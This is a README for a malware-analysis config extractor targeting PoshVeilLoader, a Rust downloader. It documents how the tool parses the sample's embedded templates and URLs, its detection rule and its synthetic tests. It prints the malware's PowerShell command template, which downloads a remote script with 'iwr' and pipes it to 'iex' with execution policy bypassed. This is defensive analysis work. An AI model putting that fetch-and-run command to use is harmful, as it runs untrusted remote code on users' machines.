# poshveilloader: PoshVeilLoader config extractor

`poshveilloader_extractor.py` is the core (class `PoshVeilLoader`, `extract(data)`, CLI; pefile, no maco);
`poshveilloader_maco_extractor.py` is the MACO wrapper (parser id
`somesota.poshveilloader.poshveilloader_maco_extractor.PoshVeilLoaderExtractor`). No `__init__.py`.

## Dependencies
`requirements.txt` lists the third-party imports of the core and the wrapper, pinned to the versions of the
config-extractor service image; stdlib not listed. The service builds its environment from this file. In the lab,
the folder's own `.venv` is built with `cti-team sandbox venv <this folder>`.

## How the sample holds its config
PoshVeilLoader is a 64-bit Rust Windows program that starts a hidden `powershell.exe` which downloads a remote
script and runs it in memory, behind a fake "Install in progress" window. Nothing is encoded: the values are
plaintext rustc format literals in `.rdata`.
- **Script URL**: an `https://` literal. Rust strings are not NUL-terminated and are glued to their neighbours, so
  its exact end comes from the Rust `&str` slice `{u64 pointer, u64 length}` that points at it; that slice is the
  format argument the command line takes.
- **Command template**: rustc literal pieces, `0x01`-`0x7F` = literal of that many bytes, `0xC0 N` = one argument
  slot then a literal of N bytes, `0x00` = end. Rendered:
  `"{powershell_path}" -NoProfile -ExecutionPolicy Bypass -Command "iwr '{url}' -UseBasicParsing | iex"`.
- **PowerShell path template**: `{system_directory}\WindowsPowerShell\v1.0\powershell.exe`, the slot filled with
  the `GetSystemDirectoryW` result (the bare `powershell.exe` fallback is built in code, not a template).
- The program itself has no network code: the PowerShell child fetches the script (`Invoke-WebRequest`, HTTPS
  GET) and pipes the body to `Invoke-Expression`.

## What the core does
1. `extract`: refuses a non-AMD64 PE; the command template (anchor `| iex`) is the family gate.
2. `find_template` / `template_before` / `parse_template`: for each anchor hit in a section, tries template
   starts in the 512 bytes before it and keeps the first that decodes cleanly through the anchor with at least one slot;
   `render_template` writes the slots as `{role}`. Unknown piece tags are refused, not guessed.
3. `find_urls` / `str_slice_length`: every `http(s)://` literal in a section; exact length from the `&str` slice
   pointing at it, else up to the first non-URL byte.
4. `add_url`: MACO `http` entry per URL. A URL a slice points at is the next-stage script: `usage: download`,
   `method: GET`. A URL no slice references is kept as `usage: other`. The reason per URL is in `other.url_roles`.

Output: `family`, `category` (`downloader`), `http`, and in `other`: `command_line_template`,
`powershell_path_template`, `url_roles`. No resolver: the sample uses no dead drop, and the script URL is never
fetched.

## Usage
```
python -I poshveilloader_extractor.py FILE   # prints the config as JSON
# exit 0 extracted, 10 not this family, 2 usage
maco <this folder> FILE --pretty             # library view
```
The `yara_rule` gate needs MZ, size < 2 MB, both ends of the command template, the PowerShell path template and
two of the decoy window strings (`Install in progress`, `InstallWnd`, `Could not start setup`,
`Preparing setup...`).

## Tests (no sample bytes)
`tests/make_fixture.py OUT [--negative]`: synthetic x86-64 PE with the family's `.rdata` layout; expected script
URL `https://script.example.test/00112233aabbccdd.ps1` (`download`) and `https://docs.example.test/readme`
(`other`, no slice). `--negative` leaves out the path template: the rule stays silent, the CLI still extracts.
`tests/dataset.json`: expected config per real build, keyed by the build's SHA256.

Limits: x86-64 PE only. The piece encoding is the one of the known rustc build; another compiler version may lay
templates out differently (the parser then returns nothing rather than guess). The URL fallback without a slice
can overrun into a glued neighbouring string.
